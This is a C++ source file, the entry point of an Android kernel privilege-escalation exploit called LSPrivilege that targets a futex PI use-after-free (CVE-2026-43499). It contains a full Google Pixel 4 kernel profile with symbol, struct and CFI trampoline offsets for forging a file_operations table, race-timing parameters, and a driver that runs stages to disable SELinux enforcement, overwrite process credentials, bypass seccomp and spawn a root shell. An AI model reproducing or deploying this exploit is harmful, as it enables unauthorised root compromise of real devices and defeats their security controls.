/*
 * LSPrivilege — CVE-2026-43499 futex PI UAF exploit
 *
 * W1: SELinux permissive -> W2: patch cred fields in place -> W3: seccomp bypass ->
 * independent root shell: ksud late-load + module watch.
 *
 * This translation unit is the thin adapter: parse, run the stage sequence and
 * map the outcome to the process exit code. Setup, attack primitives, victim
 * protocol and stage policy live in their own units under lsprivilege::attack,
 * lsprivilege::session::victim, lsprivilege::race and lsprivilege::session::stages.
 */

#include "common.h"

#include "profile/entry.h"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"
#include "route/orchestrator.hpp"

#include <array>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <memory>
#include <string>
#include <string_view>

using namespace lsprivilege;


namespace {
    /* One line that survives in the app-call logs.  The race timing depends on
     * scheduling context, and the Shizuku UserService launch path differs from
     * adb shell in nice value, cgroup placement and CPU affinity; record what
     * this run actually inherited so a failed run can be compared with a
     * successful one. */
    std::string trim_field(std::string_view field) {
        const auto first = field.find_first_not_of(" \t");
        if (first == std::string_view::npos) return {};
        const auto last = field.find_last_not_of(" \t\r\n");
        return std::string(field.substr(first, last - first + 1));
    }

    void log_process_context() {
        std::string cgroup = "?";
        if (std::FILE *file = std::fopen("/proc/self/cgroup", "r")) {
            char line[512] = {};
            if (std::fgets(line, sizeof line, file) != nullptr) {
                const std::string_view view(line);
                const auto colon = view.find_last_of(':');
                if (colon != std::string_view::npos) cgroup = trim_field(view.substr(colon + 1));
            }
            std::fclose(file);
        }
        std::string niced = "?";
        std::string cpus = "?";
        if (std::FILE *file = std::fopen("/proc/self/status", "r")) {
            char line[512] = {};
            while (std::fgets(line, sizeof line, file) != nullptr) {
                const std::string_view view(line);
                if (view.starts_with("Niced:")) {
                    niced = trim_field(view.substr(6));
                } else if (view.starts_with("Cpus_allowed_list:")) {
                    cpus = trim_field(view.substr(18));
                }
            }
            std::fclose(file);
        }
        pr_info("native context: nice=%s cpus=%s cgroup=%s\n", niced.c_str(), cpus.c_str(),
                cgroup.c_str());
    }

    /* Built-in Google Pixel 4 (flame, SM8150) profile for
     * 4.14.276-g6ef255005cea-ab9062920.  All image offsets are relative to
     * _text (0xffffff8008080000); struct offsets come from the matching
     * kernel source/config. */
    profile::kernel_offsets pixel4_profile() {
        profile::kernel_offsets p{};
        p.uname_r = "4.14.276-g6ef255005cea-ab9062920";
        p.route = profile::kRouteSigreturnStack;
        p.meta.kernel_major = 4;
        p.meta.recommend_shizuku = 0;

        p.task.pid = 0x5b8;
        p.task.cred = 0x768;
        p.task.tasks = 0x4b8;
        p.task.seccomp = 0x808;

        p.offsets.init_task = 0x2a0d500;
        p.offsets.init_cred = 0x2a1e540;
        p.offsets.root_task_group = 0x2ccced0;
        p.offsets.selinux_enforcing = 0x2e333b9;
        p.offsets.slide_nfulnl_logger = 0x2a03320;
        p.offsets.slide_boot_id = 0x2ea1c1c;

        p.misc.kernel_phys_load = 0x88080000ULL;
        p.misc.kernel_phys_offset = 0x80000000ULL;
        p.misc.image_text_base = 0xffffff8008080000ULL;

        auto &g = p.geometry.sigreturn;
        g.waiter_off = 0xb0;
        g.probe_low = 0xa9380;
        g.probe_high = 0xa9b7c;
        g.holder_get_fd_set_off = 0x3989a0;
        g.holder_core_select_off = 0x398670;
        g.holder_do_select_off = 0x398ab8;
        g.ashmem_misc_fops = 0x2b541f8;
        g.ashmem_fops = 0x22b6078;
        g.cred_uid_off = 4;
        g.cred_securebits_off = 0x24;
        g.cred_caps_off = 0x28;
        g.caps_slots = 3;
        g.futex_wake_off = 0x1e61bc;
        g.futex_wake_size = 0x47c;
        g.kaslr_align = 0x200000;
        /* These route offsets populate the fake file_operations table. This
         * kernel is built with CONFIG_CFI_CLANG: indirect calls validate the
         * target against the type's CFI jump table, so the table must hold
         * the image's CFI trampoline entries rather than raw function text.
         *   configfs_file_operations .read  -> configfs_read_file
         *   configfs_bin_file_operations .write -> configfs_write_bin_file
         *   ashmem_fops .unlocked_ioctl/.compat_ioctl/.mmap/.open/.release
         *   noop_llseek trampoline (from the llseek jump table) */
        g.configfs_read_off = 0x0203ac;
        g.configfs_write_off = 0x0208a0;
        g.ashmem_ioctl_off = 0x014ab4;
        g.ashmem_compat_ioctl_off = 0x014ab8;
        g.ashmem_mmap_off = 0x014ba8;
        g.ashmem_open_off = 0x021880;
        g.ashmem_release_off = 0x021884;
        g.noop_llseek_off = 0x012bb8;

        p.execution.recommended_main_cpu = 4;
        p.execution.recommended_consumer_cpu = 5;
        p.execution.race_route_wait_ms = 1000;
        p.execution.race_route_done_timeout_ms = 300000;
        p.execution.race_setup_settle_us = 50000;
        p.execution.race_state_poll_interval_us = 1000;
        p.execution.w1_attempts = 15;
        p.execution.w1_settle_us = 100000;
        p.execution.w2_attempts = 15;
        p.execution.w2_settle_us = 100000;
        p.execution.w3_chain_rounds = 3;
        p.execution.w3_attempts = 6;
        p.execution.w3_settle_us = 50000;
        p.execution.handoff_pre_dispatch_settle_ms = 2000;
        p.execution.handoff_module_poll_attempts = 30;
        p.execution.handoff_module_poll_interval_ms = 100;
        p.execution.handoff_enforce_poll_attempts = 200;
        p.execution.handoff_enforce_poll_interval_ms = 100;
        return p;
    }
} // namespace


int main(int argc, char **argv) {
    std::setvbuf(stdout, nullptr, _IONBF, 0);
    std::setvbuf(stderr, nullptr, _IONBF, 0);
    try {
        profile::kernel_offsets decoded = {};
        std::array<char, 256> release_buf{};
        binary_profile::component_ids ids{
            static_cast<uint16_t>(runtime::FrontendKind::RootChild),
            static_cast<uint16_t>(runtime::BackendKind::Cve2026_43499_Sigreturn),
            0,
        };

        bool app_call = false;
        bool force_attack = false;
        bool status_record = false;
        bool builtin_pixel4 = false;
        bool no_shell = false;
        bool file_logging = false;
        bool no_perf_chain = false;
        const char *shell_domain = nullptr;
        const char *prebuilt_path = nullptr;
        const char *dump_dir = nullptr;
        const char *manager_package = nullptr;
        for (int32_t i = 1; i < argc; i++) {
            if (std::string_view(argv[i]) == "--lsprivilege-app-call") {
                app_call = true;
            } else if (std::string_view(argv[i]) == "--pixel4") {
                builtin_pixel4 = true;
            } else if (std::string_view(argv[i]) == "--no-shell") {
                no_shell = true;
            } else if (std::string_view(argv[i]) == "--log-file") {
                file_logging = true;
            } else if (std::string_view(argv[i]) == "--shell-domain" && i + 1 < argc) {
                shell_domain = argv[++i];
            } else if (std::string_view(argv[i]) == "--no-perf") {
                no_perf_chain = true;
            } else if (std::string_view(argv[i]) == "--force-attack") {
                force_attack = true;
            } else if (std::string_view(argv[i]) == "--enable-status-record") {
                status_record = true;
            } else if (std::string_view(argv[i]) == "--load-prebuilt-profile" &&i + 1 < argc) {
                prebuilt_path = argv[++i];
            } else if (std::string_view(argv[i]) == "--dump-kernel-log" && i + 1 < argc) {
                dump_dir = argv[++i];
            } else if (std::string_view(argv[i]) == "--manager-package" && i + 1 < argc) {
                manager_package = argv[++i];
            } else {
                pr_error("usage: %s [--pixel4 | --lsprivilege-app-call | --load-prebuilt-profile <bin>]"
                " [--no-shell] [--shell-domain <context>] [--log-file] [--no-perf]"
                " [--dump-kernel-log <dir>] [--manager-package <pkg>]"
                " [--force-attack] [--enable-status-record]\n", argv[0]);
                return 1;
            }
        }
        if (app_call && prebuilt_path) {
            pr_error("choose one entrypoint\n");
            return 1;
        }
        if (!app_call && prebuilt_path == nullptr) builtin_pixel4 = true;
        if (builtin_pixel4 && (app_call || prebuilt_path != nullptr)) {
            pr_error("--pixel4 cannot be combined with another entrypoint\n");
            return 1;
        }
        if (status_record && !app_call) {
            pr_error("--enable-status-record requires --lsprivilege-app-call\n");
            return 1;
        }
        if (no_shell && shell_domain != nullptr) {
            pr_error("--shell-domain cannot be combined with --no-shell\n");
            return 1;
        }
        support::run_state::configure(status_record);
        log_process_context();

        int32_t loaded;
        if (builtin_pixel4) {
            decoded = pixel4_profile();
            ids = binary_profile::component_ids{
                static_cast<uint16_t>(runtime::FrontendKind::RootChild),
                static_cast<uint16_t>(runtime::BackendKind::Cve2026_43499_Sigreturn),
                static_cast<uint16_t>(profile::kRouteSigreturnStack),
            };
            loaded = 0;
        } else if (prebuilt_path != nullptr) {
            loaded = profile_entry::read_priv1_file(prebuilt_path, &decoded, release_buf.data(), release_buf.size(), &ids);
        } else if (app_call) {
            loaded = status_record
                         ? profile_entry::read_priv1_frame_stdin(
                               &decoded, release_buf.data(), release_buf.size(), &ids)
                         : profile_entry::read_priv1_stdin(
                               &decoded, release_buf.data(), release_buf.size(), &ids);
        } else {
            pr_error("no entrypoint: pass --lsprivilege-app-call or --load-prebuilt-profile <bin>\n");
            return 1;
        }
        if (loaded != 0) {
            pr_error("cannot load profile\n");
            throw FatalError{};
        }

        auto &session = session::g_exploit_session;
        session.runtime.interactive_shell = !no_shell;
        session.runtime.file_logging = file_logging;
        session.runtime.no_perf_chain = no_perf_chain;
        if (shell_domain != nullptr) session.runtime.shell_domain = shell_domain;
        if (manager_package != nullptr) session.runtime.manager_package = manager_package;
        /* The component selection comes from the wire; the route field is the
         * fallback when a middleware id was not carried. */
        if (ids.middleware == 0) {
            ids.middleware = static_cast<uint16_t>(decoded.route_kind());
        }
        const runtime::ComponentSelection selection{
            static_cast<runtime::FrontendKind>(ids.frontend),
            static_cast<runtime::BackendKind>(ids.backend),
            static_cast<runtime::MiddlewareKind>(ids.middleware),
        };
        if (!runtime::selection_supported(selection)) {
            /* Known-but-unavailable ids land here (unknown ids were rejected at
             * decode time), with the three dimensions named for diagnosis. */
            const std::string frontend(runtime::frontend_name(selection.frontend));
            const std::string backend(runtime::backend_name(selection.backend));
            const std::string middleware(runtime::middleware_name(selection.middleware));
            pr_error("unsupported component selection: frontend=%s backend=%s middleware=%s\n",
                     frontend.c_str(), backend.c_str(), middleware.c_str());
            throw FatalError{};
        }
        /* Batch 4 (D1=B): the orchestrator dispatches the catalogued pipeline
         * directly (backend steps + frontend handoff). DiagnosticStop is a
         * successful early stop (objective already met), not a full run. */
        const runtime::RunResult result = runtime::run_orchestrated_pipeline(
            session, selection, decoded, dump_dir, force_attack);
        switch (result.code) {
            case runtime::RunCode::Rejected:
                pr_error("orchestrator rejected the component selection\n");
                throw FatalError{};
            case runtime::RunCode::Failed:
                return 1;
            case runtime::RunCode::Completed:
            case runtime::RunCode::DiagnosticStop:
                return 0;
        }
        throw FatalError{};
    } catch (const FatalError &) {
        return 1;
    }
}
